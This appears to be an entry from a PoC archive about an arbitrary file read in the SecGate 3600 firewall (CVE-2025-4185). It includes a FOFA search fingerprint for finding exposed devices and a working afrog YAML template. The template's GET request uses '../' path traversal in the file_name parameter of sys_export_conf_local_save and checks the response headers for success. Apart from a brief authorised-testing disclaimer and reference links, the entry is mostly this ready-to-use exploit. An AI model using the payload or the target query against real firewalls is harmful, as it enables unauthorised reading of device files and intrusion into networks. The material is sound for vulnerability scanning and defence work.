---
title: 'secworld-secgate3600-obj-area-export-save-fileread: 网神SecGate 3600 防火墙 obj_area_export_save 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 网神SecGate 3600 防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-obj-area-export-save-fileread.yaml
biupoc_url: https://poc.biu.life/ti/C9cANaQSZjikX3sP6Y37j3hKhxZkVimBoWXKxZ3eUSCxGrCe1ZG1rOZpIY_OUGskSq1tYcmJMo1IwR9oowNljFsiHOrdkWOQa3CGCOH6-VbLUEhf1POxe8VB4bt4a7dyaw_zWP3z9Tm7vQVuPGo9cp7HVp9BUmg7cx2XJCW6uVBaH4rWRTo
references:
- https://cve.imfht.com/detail/CVE-2025-4185?lang=en
- https://nvd.nist.gov/vuln/detail/cve-2025-4185
- https://www.cvedetails.com/cve/CVE-2025-4185/
- https://access.redhat.com/security/cve/cve-2025-4185
- https://cert.kenet.or.ke/cve-2025-4185-wangshen-secgate-3600-file-path-traversal-vulnerability
---

# secworld-secgate3600-obj-area-export-save-fileread: 网神SecGate 3600 防火墙 obj_area_export_save 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C9cANaQSZjikX3sP6Y37j3hKhxZkVimBoWXKxZ3eUSCxGrCe1ZG1rOZpIY_OUGskSq1tYcmJMo1IwR9oowNljFsiHOrdkWOQa3CGCOH6-VbLUEhf1POxe8VB4bt4a7dyaw_zWP3z9Tm7vQVuPGo9cp7HVp9BUmg7cx2XJCW6uVBaH4rWRTo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：网神SecGate 3600 防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="

## PoC

```yaml
id: secworld-secgate3600-obj-area-export-save-fileread

info:
  name: 网神SecGate 3600 防火墙 obj_area_export_save 任意文件读取
  author: Observer
  severity: high
  verified: true
  description: |
    FOFA: fid="1Lh1LHi6yfkhiO83I59AYg=="
  tags: secworld,fileread
  created: 2023/12/07

rules:
  r0:
    request:
      method: GET
      path: /?g=sys_export_conf_local_save&file_name=../modules/system/import_export.mds
    expression: |
      response.status == 200 && 
      response.headers['content-type'].contains('application/octet-stream') && 
      response.headers['content-disposition'].contains('modules/system/import_export.mds')
expression: r0()
```

独立文件：[`pocs/2025/2025_secworld-secgate3600-obj-area-export-save-fileread-网神secgate-3600-防火墙-obj-area-export-save.yaml`](../../pocs/2025/2025_secworld-secgate3600-obj-area-export-save-fileread-网神secgate-3600-防火墙-obj-area-export-save.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secworld-secgate3600-obj-area-export-save-fileread.yaml
- https://cve.imfht.com/detail/CVE-2025-4185?lang=en
- https://nvd.nist.gov/vuln/detail/cve-2025-4185
- https://www.cvedetails.com/cve/CVE-2025-4185/
- https://access.redhat.com/security/cve/cve-2025-4185
- https://cert.kenet.or.ke/cve-2025-4185-wangshen-secgate-3600-file-path-traversal-vulnerability
